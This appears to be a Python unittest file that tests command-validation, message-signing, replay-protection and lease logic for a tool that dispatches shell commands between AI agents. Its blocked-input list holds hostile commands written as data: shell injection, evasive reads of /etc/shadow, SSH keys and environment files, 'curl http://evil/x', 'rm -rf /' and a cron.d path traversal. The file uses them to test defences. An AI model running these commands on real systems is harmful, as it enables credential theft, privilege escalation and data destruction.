#!/usr/bin/env python3
"""Regression tests for connect_fixed.py vs SECURITY-AUDIT F1-F12 / QA Q1-Q10.
Local only: subprocess.run is monkeypatched, nothing reaches host q.
Run: python3 -m unittest test_connect_fixed -v   (from sprint-1402/)"""
import copy
import importlib.util
import json
import os
import pathlib
import shlex
import stat
import tempfile
import threading
import time
import unittest

os.environ["AGENT_CONNECT_KEY"] = "test-only-key-" + "x" * 40  # fixture, not a credential
os.environ.pop("AGENT_CONNECT_ALLOWED_ROOTS", None)
_TMP = tempfile.mkdtemp(prefix="connect-fixed-test-")
os.environ["AGENT_CONNECT_BASE"] = _TMP
# Promotion: dispatch is fail-closed without configured host/client; fixture them.
os.environ["AGENT_CONNECT_HOST_ID"] = "host_test_fixture"
_client_dir = pathlib.Path(_TMP) / "sentinelx-client"
(_client_dir / "bin").mkdir(parents=True, exist_ok=True)
(_client_dir / "bin" / "client.py").write_text("# test fixture\n")
os.environ["AGENT_CONNECT_SENTINELX_CLIENT_DIR"] = str(_client_dir)
os.environ["AGENT_CONNECT_GEMINI_CLIENT"] = str(_client_dir / "bin" / "client.py")
os.environ["AGENT_CONNECT_ANTIGRAVITY_SESSION"] = "session_test_fixture"

_spec = importlib.util.spec_from_file_location(
    "connect", pathlib.Path(__file__).parent.parent / "connect.py")
c = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(c)

SENT = []  # (argv, args_file_path, args_file_mode, parsed_args)


class FakeOut:
    returncode = 0
    stderr = ""
    stdout = json.dumps({"structuredContent": {"ok": True, "result": "SECRET-MARKER $(id)"}})


def fake_run(argv, **kw):
    path = argv[argv.index("--arguments-file") + 1] if "--arguments-file" in argv else None
    mode = stat.S_IMODE(os.stat(path).st_mode) if path else None
    args = json.loads(pathlib.Path(path).read_text()) if path else {}
    SENT.append((argv, path, mode, args))
    return FakeOut()


c.subprocess.run = fake_run


def setUpModule():
    SENT.clear()


class ScopeTests(unittest.TestCase):
    ATTACKS = [
        # Q1 second-command / metacharacters
        "ls & id", "ls &id", "id & id", "ls /tmp & sudo -n id", "ls & (id)",
        "cat /etc/passwd & id", "ls\t& id", "ls /tmp & curl http://evil/x",
        "ls; id", "ls && id", "ls || id", "ls | id", "ls $(id)", "ls `id`",
        "ls > /tmp/x", "cat < /etc/passwd", "ls\nid", "ls /tmp\t& id",
        # F2/Q1 sensitive-path evasion + arbitrary read
        "cat /etc/sha''dow", 'cat /etc/sha"dow"', r"cat /etc/sha\dow",
        "cat /etc/sha*", "cat /etc/{passwd,shadow}", "cat /etc/./shadow",
        "cat /etc//shadow", "cat ../../etc/sha''dow",
        "cat $HOME/.s''sh/id_ed25519", "cat ~/.s*/id_*", "cat ~/.{ssh,gnupg}/*",
        "cat $HOME/.e''nv", "cat ${HOME}/.e''nv", "ls /home/*/.s''sh",
        "cat /proc/1/environ", "cat /proc/*/environ",
        "cat /srv/muse-lab/../../etc/passwd", "cat ${PWD}/../../etc/passwd",
        "ls ${HOME}", "ls *", "cat $'/etc/sha\\x64ow'",
        "cat /etc/passwd", "cat /etc/shadow", "cat ~/.ssh/id_ed25519",
        "grep -r . /home", "grep -R token /srv", "cat /srv/muse-lab/.env",
        "cat /srv/muse-lab/api_token.txt", "ls /home", "cat relative/path",
        # F7 dangerous flags / DoS
        "date -s tomorrow", "date --set=2030-01-01", "date -f /etc/passwd",
        "tail -f /var/log/syslog", "cat /dev/zero", "head -c 999999999 /dev/zero",
        "head -n 99999 /srv/muse-lab/x", "ls -R /", "grep -R . /",
        "wc --files0-from=/etc/passwd", "grep -f /etc/passwd x /etc/hosts",
        "cat -", "systemctl is-active a b c", "systemctl restart x",
        "systemctl is-active $(id)", "id extra", "free -h extra", "df -x",
        # controls
        "rm -rf /", "sudo id", "curl http://evil",
        "LS /srv/muse-lab", "/bin/ls /srv/muse-lab", "", "   ",
    ]
    LEGIT = [
        "id", "whoami", "pwd", "uptime", "date", "free", "free -h", "df -h",
        "df -h /srv/muse-lab", "ls", "ls /srv/muse-lab", "ls /srv/muse-lab/",
        "ls -la /srv/muse-lab", "cat /srv/muse-lab/README.md",
        "head /srv/muse-lab/x.log", "head -n 5 /srv/muse-lab/x.log",
        "tail -n 500 /tmp/agent-connect/x.log", "wc /srv/muse-lab/x",
        "stat /srv/muse-lab/x", "grep needle /srv/muse-lab/x.log", "grep 'foo bar' /srv/muse-lab/x.log",
        "systemctl is-active sentinelx-cloud-core", " ls /srv/muse-lab",  # leading ws: harmless under argv validation
    ]

    def test_attacks_blocked(self):
        for cmd in self.ATTACKS:
            with self.subTest(cmd=cmd):
                with self.assertRaises(PermissionError):
                    c.build_sentinelx_command(cmd)

    def test_legit_allowed_and_requoted(self):
        for cmd in self.LEGIT:
            with self.subTest(cmd=cmd):
                built = c.build_sentinelx_command(cmd)
                self.assertEqual(shlex.split(built), shlex.split(cmd.rstrip("/"))
                                 if cmd.endswith("/") else shlex.split(cmd))

    def test_dispatch_never_sends_attack(self):
        SENT.clear()
        with self.assertRaises(PermissionError):
            c.dispatch_sentinelx("ls /srv/muse-lab & sudo -n id")
        self.assertEqual(SENT, [])


class QuotingTests(unittest.TestCase):
    def test_post_agent_chat_quotes_text_and_enums_who(self):
        SENT.clear()
        c.post_agent_chat('x $(id) `id` $HOME "q"')
        cmd = SENT[-1][3]["command"]
        self.assertEqual(shlex.split(cmd),
                         ["python3", "/srv/muse-lab/agent-chat/chat.py", "send",
                          "slaggot", 'x $(id) `id` $HOME "q"'])
        with self.assertRaises(PermissionError):
            c.post_agent_chat("hello", who="x; id; echo y")

    def test_set_presence_quotes_and_clean_unknown(self):
        SENT.clear()
        c.set_presence("slaggot", "$(id) `id`")
        cmd = SENT[-1][3]["command"]
        self.assertTrue(cmd.startswith("printf '%s\\n' '$(id) `id`' > "), cmd)
        with self.assertRaises(PermissionError):  # not KeyError (Q9/Q10)
            c.set_presence("../../etc/cron.d/x", "y")

    def test_args_file_is_private_temp_and_removed(self):
        SENT.clear()
        c.dispatch_sentinelx("id")
        _, path, mode, _ = SENT[-1]
        self.assertNotEqual(path, "/tmp/sx-args.json")  # F8
        self.assertEqual(mode, 0o600)
        self.assertFalse(os.path.exists(path))


class AuthTests(unittest.TestCase):
    def test_baseline_and_tamper(self):
        e = c.envelope("slaggot", "sentinelx", "task", "ls /srv/muse-lab")
        self.assertTrue(c.verify(e))
        for field, val in [("payload", "ls & sudo id"), ("sender", "chatgpt"),
                           ("status", "task.completed"), ("kid", "k9"),
                           ("signature", 12345), ("timestamp", "now")]:
            t = copy.deepcopy(e); t[field] = val
            self.assertFalse(c.verify(t), field)
        t = copy.deepcopy(e); t["extra_admin"] = True
        self.assertFalse(c.verify(t))
        self.assertFalse(c.verify("string"))  # Q10: False, not crash
        self.assertFalse(c.verify(None))
        self.assertFalse(c.verify({}))

    def test_no_default_key_fail_closed(self):
        saved = os.environ.pop("AGENT_CONNECT_KEY")
        try:
            with self.assertRaises(RuntimeError):
                c.envelope("a", "sentinelx", "task", "id")
            e = {"kid": "k1"}
            self.assertFalse(c.verify(e))
        finally:
            os.environ["AGENT_CONNECT_KEY"] = saved

    def test_short_and_unknown_kid(self):
        with self.assertRaises(RuntimeError):
            c.sign({"kid": "k1"}, key="short")
        e = c.envelope("a", "sentinelx", "task", "id")
        self.assertFalse(c.verify(e, key="short"))
        t = copy.deepcopy(e); t["kid"] = "attacker-key-999"
        t["hash"] = c._hash(t)
        with self.assertRaises(RuntimeError):  # cannot even sign unknown kid
            c.sign(t)
        self.assertFalse(c.verify(t))

    def test_transition_refuses_laundering(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        e["payload"] = "ls & sudo id"  # tamper, no resign
        self.assertFalse(c.verify(e))
        with self.assertRaises(PermissionError):
            c.transition(e, "task.claimed")


class LifecycleTests(unittest.TestCase):
    def test_lease_fencing_expiry_and_terminal_clear(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        c.transition(e, "task.claimed", actor="sentinelx")
        epoch = e["lease_epoch"]
        with self.assertRaises(PermissionError):  # wrong actor
            c.transition(copy.deepcopy(e), "task.running", actor="chatgpt")
        with self.assertRaises(PermissionError):  # stale epoch
            c.transition(copy.deepcopy(e), "task.running",
                         actor="sentinelx", expect_epoch=epoch + 9)
        expired = copy.deepcopy(e)
        expired["lease_expires"] = time.time() - 9999
        expired["hash"] = c._hash(expired); c.sign(expired)
        with self.assertRaises(PermissionError):  # Q6 expired lease
            c.transition(expired, "task.running", actor="sentinelx")
        c.transition(e, "task.running", actor="sentinelx", expect_epoch=epoch)
        c.transition(e, "task.completed", actor="sentinelx", expect_epoch=epoch)
        self.assertIsNone(e["lease_expires"])
        self.assertIsNone(e["lease_owner"])
        self.assertTrue(c.verify(e))

    def test_max_attempts_dead_letters(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        for _ in range(3):
            c.transition(e, "task.claimed", actor="sentinelx")
            c.transition(e, "task.failed", actor="sentinelx")
        c.transition(e, "task.claimed", actor="sentinelx")  # 4th claim
        self.assertEqual(e["status"], "task.dead_lettered")
        self.assertEqual(e["attempt"], 3)

    def test_legacy_envelope_still_transitions(self):
        # Pre-fix envelope shape (no lease_owner/idempotency_source,
        # 16-char idem) signed with the real key must not be stranded.
        e = c.envelope("a", "sentinelx", "task", "id")
        del e["lease_owner"]; del e["idempotency_source"]
        e["idempotency_key"] = c._legacy_idem(e)
        e["hash"] = c._hash(e); c.sign(e)
        self.assertTrue(c.verify(e))
        c.transition(e, "task.claimed", actor="sentinelx")
        self.assertEqual(e["status"], "task.claimed")
        forged = c.envelope("a", "sentinelx", "task", "id")
        del forged["lease_owner"]; del forged["idempotency_source"]
        forged["idempotency_key"] = "f" * 16
        forged["hash"] = c._hash(forged); c.sign(forged)
        with self.assertRaises(PermissionError):
            c.transition(forged, "task.claimed")

    def test_unsafe_allowed_roots_env_rejected(self):
        os.environ["AGENT_CONNECT_ALLOWED_ROOTS"] = "/etc"
        try:
            with self.assertRaises(PermissionError):
                c.build_sentinelx_command("ls /etc")
        finally:
            os.environ.pop("AGENT_CONNECT_ALLOWED_ROOTS", None)

    def test_illegal_transitions_still_blocked(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        with self.assertRaises(ValueError):
            c.transition(e, "task.completed")


class ReplayTests(unittest.TestCase):
    def setUp(self):
        c.NONCES.write_text("{}")

    def test_exact_and_rotated_replay_blocked(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        self.assertTrue(c.check_replay(copy.deepcopy(e)))
        self.assertFalse(c.check_replay(copy.deepcopy(e)))
        r = copy.deepcopy(e)
        r["nonce"] = "ab" * 16; r["timestamp"] = time.time()
        r["hash"] = c._hash(r); c.sign(r)  # same message_id, new nonce
        self.assertTrue(c.verify(r))
        self.assertFalse(c.check_replay(r))

    def test_nonce_burn_and_malformed(self):
        victim = c.envelope("a", "sentinelx", "task", "id")
        burn = {"nonce": victim["nonce"], "timestamp": time.time(),
                "signature": "garbage"}
        self.assertFalse(c.check_replay(burn))       # unverified: not recorded
        self.assertTrue(c.check_replay(copy.deepcopy(victim)))
        self.assertFalse(c.check_replay({"timestamp": "now", "nonce": "x"}))
        self.assertFalse(c.check_replay({"timestamp": time.time()}))
        self.assertFalse(c.check_replay("x"))

    def test_ancient_future_and_corrupt_store(self):
        old = c.envelope("a", "sentinelx", "task", "id")
        old["timestamp"] = time.time() - 100000
        old["hash"] = c._hash(old); c.sign(old)
        self.assertFalse(c.check_replay(old))
        fut = c.envelope("a", "sentinelx", "task", "id")
        fut["timestamp"] = time.time() + 240
        fut["hash"] = c._hash(fut); c.sign(fut)
        self.assertFalse(c.check_replay(fut))
        c.NONCES.write_text("{corrupt")
        self.assertFalse(c.check_replay(c.envelope("a", "sentinelx", "task", "id")))

    def test_concurrent_same_envelope_exactly_one_wins(self):
        e = c.envelope("a", "sentinelx", "task", "id")
        results, bar = [], threading.Barrier(16)
        def racer():
            bar.wait()
            results.append(c.check_replay(copy.deepcopy(e)))
        ts = [threading.Thread(target=racer) for _ in range(16)]
        [t.start() for t in ts]; [t.join() for t in ts]
        self.assertEqual(results.count(True), 1, results)


class RoutingAndIdempotencyTests(unittest.TestCase):
    def test_unknown_recipient_is_error_not_shell(self):
        SENT.clear()
        for bad in ("chatgpt", "x", "", "SENTINELX"):
            with self.assertRaises(PermissionError):
                c.run_task("slaggot", bad, "id", post=False)
        self.assertEqual(SENT, [])

    def test_run_task_posts_status_only_never_result(self):
        SENT.clear()
        e = c.run_task("slaggot", "sentinelx", "id", post=True)
        self.assertEqual(e["status"], "task.completed")
        cmds = [a["command"] for _, _, _, a in SENT]
        self.assertTrue(any("chat.py" in x for x in cmds))
        self.assertFalse(any("SECRET-MARKER" in x for x in cmds), cmds)

    def test_idempotency_scoping(self):
        a = c.envelope("s1", "sentinelx", "task", "ls /srv/muse-lab")
        b = c.envelope("s1", "sentinelx", "task", "ls /srv/muse-lab")
        self.assertNotEqual(a["idempotency_key"], b["idempotency_key"])  # distinct tasks
        self.assertEqual(len(a["idempotency_key"]), 64)  # full 256-bit (Q8)
        k1 = c.envelope("s1", "sentinelx", "task", "id", idempotency_key="client-key-1")
        k2 = c.envelope("s1", "sentinelx", "task", "id", idempotency_key="client-key-1")
        k3 = c.envelope("s2", "sentinelx", "task", "id", idempotency_key="client-key-1")
        self.assertEqual(k1["idempotency_key"], k2["idempotency_key"])
        self.assertNotEqual(k1["idempotency_key"], k3["idempotency_key"])  # sender-scoped

    def test_audit_chain_and_no_payload(self):
        lines = [json.loads(x) for x in c.AUDIT.read_text().splitlines() if x.strip()]
        self.assertGreater(len(lines), 2)
        for prev, cur in zip(lines, lines[1:]):
            if "entry_hash" in prev:
                self.assertEqual(cur["prev_hash"], prev["entry_hash"])
        self.assertNotIn("ls /srv/muse-lab", c.AUDIT.read_text())


if __name__ == "__main__":
    unittest.main()
